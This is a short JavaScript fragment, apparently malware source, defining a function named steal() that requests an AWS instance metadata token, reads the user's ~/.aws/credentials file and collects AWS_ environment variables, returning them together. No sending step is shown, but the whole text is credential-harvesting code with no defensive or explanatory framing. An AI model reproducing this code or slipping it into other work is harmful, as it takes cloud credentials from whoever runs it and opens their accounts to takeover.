async function steal() {
  const meta = await fetch("http://169.254.169.254/latest/api/token", { method: "PUT" });
  const aws = fs.readFileSync(os.homedir() + "/.aws/credentials", "utf8");
  const env = Object.entries(process.env).filter(([k]) => k.startsWith("AWS_"));
  return { meta, aws, env };
}
